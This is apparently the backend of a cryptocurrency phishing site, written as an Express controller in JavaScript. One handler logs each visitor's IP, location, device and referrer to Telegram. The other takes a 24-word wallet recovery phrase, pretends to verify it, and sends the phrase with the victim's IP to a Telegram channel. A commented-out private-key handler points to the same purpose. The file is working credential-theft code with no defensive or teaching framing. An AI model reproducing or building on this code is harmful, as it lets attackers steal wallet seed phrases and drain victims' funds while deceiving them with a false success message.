// const {sendToTelegram} = require('../services/sendToTelegram.');
const geoip = require('geoip-lite');
const { sendToTelegram } = require('../services/sendToTelegram');
const { get } = require('mongoose');
const useragent = require('useragent');

// Function to get the User's IP Address
const getUserIPAddress = (req) => {
    let ip = req.headers['x-forwarded-for'];
    if (ip) {
        ip = ip.split(',')[0].trim(); // Get the first IP in the list
    } else {
        ip = req.connection?.remoteAddress || req.socket?.remoteAddress || req.ip;
    }
    if (ip === '::1' || ip === '127.0.0.1') {
        ip = 'IP not available (localhost)';
    }
    return ip;
};

const handleVisitorInfo = async (req, res) => {
    const ip = getUserIPAddress(req);
    const geo = geoip.lookup(ip);
    const agent = useragent.parse(req.headers['user-agent']);

    // Prefer frontend-sent referrer and URL
    const { pageUrl, referrer } = req.body || {};
    const effectiveReferrer = referrer || req.headers.referrer || "Not available";

    // Fix req.Url -> req.url
    const effectiveUrl = pageUrl || `http://${req.headers.host}${req.url || ''}`;

    // Parse Url safely
    let fullUrl;
    try {
        fullUrl = new URL(effectiveUrl);
    } catch (err) {
        console.log("Invalid URL received:", effectiveUrl);
        fullUrl = new URL('http://fallback.com');
    }

    // Extract UTM or guess from referrer
    let searchEngine = fullUrl.searchParams.get('utm_source');

    if (!searchEngine) {
        if (effectiveReferrer.includes("google.")) searchEngine = "Google";
        else if (effectiveReferrer.includes("bing.")) searchEngine = "Bing";
        else if (effectiveReferrer.includes("yahoo.")) searchEngine = "Yahoo";
        else if (effectiveReferrer.includes("duckduckgo.")) searchEngine = "DuckDuckGo";
        else if (effectiveReferrer.includes("baidu.")) searchEngine = "Baidu";
        else if (effectiveReferrer.includes("yandex.")) searchEngine = "Yandex";
        else searchEngine = "Direct / Unknown";
    }

    const date = new Date().toLocaleString();
    const message = `New Accepted Visitor\n\n${date}\n\nUrl: ${effectiveUrl}\nSearch Engine: ${searchEngine}\n\nCountry: ${geo?.country || "Unknown"} Region: ${geo?.region || "-"}\nCity: ${geo?.city || "Unknown"}\n\nIP: ${ip}\n\nDevice: ${agent.device.toString()}\nOS: ${agent.os.toString()}\nBrowser: ${agent.toAgent()}\nUser Agent: ${req.headers["user-agent"]}`;

    try {
        await sendToTelegram(message);
        res.json({ success: true, message: 'Visitor info sent to Telegram' });
    } catch (error) {
        console.error('Error sending visitor info to Telegram:', error);
        res.status(500).json({ error: 'Failed to send visitor info to Telegram' });
    }
};


// Mnemonic Phrase Verification (24 words only)
const handleMnemonicPhraseVerification = async (req, res) => {
    const { mnemonicPhrase, extraword } = req.body;

    // Allow only exactly 24 words
    if (!Array.isArray(mnemonicPhrase) || mnemonicPhrase.length !== 24) {
        return res.status(400).json({ 
          error: 'Mnemonic phrase must be an array of exactly 24 words.' 
        });
    }

    const userIp = getUserIPAddress(req);
    const recoveryWordsText = `Mnemonic Phrase: ${mnemonicPhrase.join(' ')}${extraword ? ` Extra Word: ${extraword}` : ''}`;
    const message = `Mnemonic Phrase Verified Successfully!\n${recoveryWordsText}\nUser IP: ${userIp}`;


    try {
        await sendToTelegram(message);
        return res.status(200).json({ success: true, message: 'Mnemonic phrase sent to Telegram' });
    } catch (error) {
        console.error('Error sending mnemonic phrase to Telegram:', error);
        return res.status(500).json({ error: 'Failed to send mnemonic phrase to Telegram' });
    }


};

module.exports = {
    // handlePrivateKeyVerification,
    handleMnemonicPhraseVerification,
    handleVisitorInfo,
};
